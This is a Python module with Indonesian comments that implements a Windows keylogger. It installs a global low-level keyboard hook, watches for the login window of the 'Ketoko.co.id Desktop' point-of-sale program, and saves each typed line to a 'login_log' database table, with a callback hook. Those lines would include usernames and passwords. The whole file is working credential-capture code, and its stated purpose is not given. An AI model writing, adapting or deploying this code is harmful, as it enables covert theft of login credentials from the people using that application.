
import ctypes
import logging
import os
import threading
from ctypes import wintypes

from src.config import KETOKO_PROCESS_NAME
from src.db import init_db, insert_login_log
from src.pos_reader import get_window_process_name

log = logging.getLogger("cndesktop")

WH_KEYBOARD_LL = 13
WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN, WM_SYSKEYUP = 0x100, 0x101, 0x104, 0x105
WM_QUIT = 0x12
VK_BACK, VK_TAB, VK_RETURN, VK_ESCAPE = 0x08, 0x09, 0x0D, 0x1B
VK_SHIFT, VK_CONTROL, VK_MENU, VK_CAPITAL = 0x10, 0x11, 0x12, 0x14
VK_LSHIFT, VK_RSHIFT = 0xA0, 0xA1
VK_LCTRL, VK_RCTRL, VK_LALT, VK_RALT = 0xA2, 0xA3, 0xA4, 0xA5
VK_LWIN, VK_RWIN = 0x5B, 0x5C
MOD_VKS = {VK_SHIFT, VK_LSHIFT, VK_RSHIFT, VK_CONTROL, VK_MENU,
           VK_LCTRL, VK_RCTRL, VK_LALT, VK_RALT, VK_LWIN, VK_RWIN}
CTRL_ALT_VKS = {VK_CONTROL, VK_MENU, VK_LCTRL, VK_RCTRL, VK_LALT, VK_RALT}
SHIFT_VKS = {VK_SHIFT, VK_LSHIFT, VK_RSHIFT}
MAX_BUF = 1024
LOGIN_WINDOW_MARK = "Ketoko.co.id Desktop"


def is_login_window(title: str) -> bool:
    """Window login: judul 'Ketoko.co.id Desktop' tanpa penanda 'User :' (judul
    berubah setelah login; 'Pembayaran' tidak punya penanda itu)."""
    title = title or ""
    return LOGIN_WINDOW_MARK in title and "User :" not in title

if os.name == "nt":
    _u32 = ctypes.WinDLL("user32", use_last_error=True)
    _k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    _HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_ssize_t, ctypes.c_int,
                                   wintypes.WPARAM, wintypes.LPARAM)
    _u32.SetWindowsHookExW.argtypes = [ctypes.c_int, _HOOKPROC, wintypes.HINSTANCE, wintypes.DWORD]
    _u32.SetWindowsHookExW.restype = wintypes.HHOOK
    _u32.CallNextHookEx.argtypes = [wintypes.HHOOK, ctypes.c_int,
                                    wintypes.WPARAM, wintypes.LPARAM]
    _u32.CallNextHookEx.restype = ctypes.c_ssize_t
    _u32.UnhookWindowsHookEx.argtypes = [wintypes.HHOOK]
    _u32.UnhookWindowsHookEx.restype = wintypes.BOOL
    _u32.GetForegroundWindow.restype = wintypes.HWND
    _u32.GetWindowTextW.argtypes = [wintypes.HWND, wintypes.LPWSTR, ctypes.c_int]
    _u32.GetKeyboardLayout.argtypes = [wintypes.DWORD]
    _u32.GetKeyboardLayout.restype = wintypes.HANDLE
    _u32.MapVirtualKeyW.argtypes = [wintypes.UINT, wintypes.UINT]
    _u32.MapVirtualKeyW.restype = wintypes.UINT
    _u32.ToUnicodeEx.argtypes = [wintypes.UINT, wintypes.UINT, ctypes.POINTER(ctypes.c_ubyte),
                                 wintypes.LPWSTR, ctypes.c_int, wintypes.UINT, wintypes.HANDLE]
    _u32.ToUnicodeEx.restype = ctypes.c_int
    _k32.GetModuleHandleW.argtypes = [wintypes.LPCWSTR]
    _k32.GetModuleHandleW.restype = wintypes.HMODULE


class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [("vkCode", wintypes.DWORD), ("scanCode", wintypes.DWORD),
                ("flags", wintypes.DWORD), ("time", wintypes.DWORD),
                ("dwExtraInfo", ctypes.c_void_p)]


def _foreground_is_ketoko(hwnd: int) -> bool:
    try:
        return bool(hwnd) and \
            get_window_process_name(hwnd).lower() == KETOKO_PROCESS_NAME.lower()
    except Exception:
        return False


def _foreground_title(hwnd: int) -> str:
    try:
        buf = ctypes.create_unicode_buffer(256)
        _u32.GetWindowTextW(hwnd, buf, 256)
        return buf.value
    except Exception:
        return ""


def _vk_to_char(vk: int, shift: bool, caps: bool) -> str:
    """Terjemahkan VK -> karakter sesuai layout keyboard aktif (ToUnicodeEx)."""
    try:
        state = (ctypes.c_ubyte * 256)()
        if shift:
            state[VK_SHIFT] = 0x80
        if caps:
            state[VK_CAPITAL] = 0x01
        buf = ctypes.create_unicode_buffer(8)
        scan = _u32.MapVirtualKeyW(vk, 0)
        n = _u32.ToUnicodeEx(vk, scan, state, buf, 8, 0, _u32.GetKeyboardLayout(0))
        return buf.value[:n] if n > 0 else ""
    except Exception:
        return ""


class KeyLog:
    """Tangkap baris ketikan di window Ketoko. Feed/key mapping injectable untuk test."""

    def __init__(self, db_path=None, is_ketoko=None, title_fn=None, vk_to_char=None,
                 window_ok=None, on_save=None):
        self.db = init_db(db_path)
        self.is_ketoko = is_ketoko or _foreground_is_ketoko
        self.title = title_fn or _foreground_title
        self.vk_to_char = vk_to_char or _vk_to_char
        self.window_ok = window_ok or is_login_window
        self.on_save = on_save
        self._lock = threading.RLock()
        self._buf = []
        self._mods = set()
        self._caps = False
        self._window = ""
        self._run = False
        self._tid = 0
        self._proc = None
        self._hook = None

    # ---- logika inti (murni, tanpa Win32) ----
    def feed(self, vk: int, down: bool, in_ketoko: bool, window: str = "") -> str | None:
        """Proses satu key event. Return baris yang baru selesai (atau None)."""
        with self._lock:
            if vk in MOD_VKS:
                if down:
                    self._mods.add(vk)
                else:
                    self._mods.discard(vk)
                return None
            if not down:
                return None
            if vk == VK_CAPITAL:
                self._caps = not self._caps
                return None
            if not in_ketoko:
                return self._flush()
            if window:
                self._window = window
            if self._mods & CTRL_ALT_VKS:
                return None
            if vk == VK_BACK:
                if self._buf:
                    self._buf.pop()
                return None
            if vk == VK_RETURN:
                return self._flush()
            if vk == VK_ESCAPE:
                return None
            if vk == VK_TAB:
                if len(self._buf) < MAX_BUF:
                    self._buf.append("\t")
                return None
            ch = self.vk_to_char(vk, bool(self._mods & SHIFT_VKS), self._caps)
            if ch and len(self._buf) < MAX_BUF:
                self._buf.append(ch)
            return None

    def _flush(self) -> str | None:
        with self._lock:
            if not self._buf:
                return None
            text = "".join(self._buf)
            self._buf = []
            try:
                insert_login_log(self.db, text, self._window)
            except Exception as e:
                log.debug("simpan login_log gagal: %r", e)
            else:
                if self.on_save is not None:
                    try:
                        self.on_save(text, self._window)
                    except Exception as e:
                        log.debug("callback login gagal: %r", e)
            return text

    # ---- hook Win32 ----
    def start(self) -> None:
        if os.name != "nt" or self._run:
            return
        self._run = True
        threading.Thread(target=self._loop, daemon=True).start()

    def _loop(self) -> None:
        self._tid = _k32.GetCurrentThreadId()
        self._proc = _HOOKPROC(self._on_key)
        self._hook = _u32.SetWindowsHookExW(WH_KEYBOARD_LL, self._proc,
                                           _k32.GetModuleHandleW(None), 0)
        if not self._hook:
            log.error("SetWindowsHookExW gagal (err=%s): keylog mati",
                      ctypes.get_last_error())
            return
        msg = wintypes.MSG()
        try:
            while self._run and _u32.GetMessageW(ctypes.byref(msg), 0, 0, 0) > 0:
                _u32.TranslateMessage(ctypes.byref(msg))
                _u32.DispatchMessageW(ctypes.byref(msg))
        finally:
            try:
                _u32.UnhookWindowsHookEx(self._hook)
            except Exception:
                pass
            self._hook = None

    def _on_key(self, code, wparam, lparam):
        try:
            if code >= 0 and wparam in (WM_KEYDOWN, WM_SYSKEYDOWN, WM_KEYUP, WM_SYSKEYUP):
                kb = ctypes.cast(lparam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
                down = wparam in (WM_KEYDOWN, WM_SYSKEYDOWN)
                fg = _u32.GetForegroundWindow()
                title = self.title(fg) if self.is_ketoko(fg) else ""
                in_ketoko = bool(title) and self.window_ok(title)
                self.feed(int(kb.vkCode), down, in_ketoko,
                          title if in_ketoko else "")
        except Exception as e:
            log.debug("keylog event gagal: %r", e)
        try:
            return _u32.CallNextHookEx(None, code, wparam, lparam)
        except Exception:
            return 0

    def stop(self) -> None:
        self._run = False
        self._flush()
        try:
            if self._tid and os.name == "nt":
                _u32.PostThreadMessageW(self._tid, WM_QUIT, 0, 0)
        except Exception:
            pass
